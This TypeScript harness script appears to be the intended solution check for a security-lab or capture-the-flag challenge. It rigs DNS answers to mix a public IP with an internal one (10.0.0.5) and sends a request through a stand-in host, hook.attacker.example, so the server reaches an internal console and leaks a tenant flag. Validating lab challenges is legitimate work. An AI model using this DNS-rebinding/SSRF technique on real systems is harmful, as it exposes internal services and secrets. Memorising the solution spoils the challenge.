import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  await c.req('/api/dns', {
    method: 'PUT',
    body: JSON.stringify({ answers: ['93.184.216.34', '10.0.0.5'] }),
  });
  const r = await c.post('/api/test', { url: 'http://hook.attacker.example/console' });
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
